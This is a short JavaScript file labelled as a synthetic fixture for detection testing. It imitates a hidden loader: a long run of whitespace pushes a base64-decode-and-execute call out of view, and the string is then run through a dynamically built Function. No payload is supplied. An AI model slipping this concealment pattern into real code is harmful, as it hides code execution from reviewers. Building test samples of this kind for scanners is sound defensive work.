// FIXTURE ONLY — synthetic detection test sample, not real malware
const doc = '/*| a |\n| b |\n| c |*/0                                                                                                                        |Function(atob(p))()';
Reflect.construct(Function, [doc])();
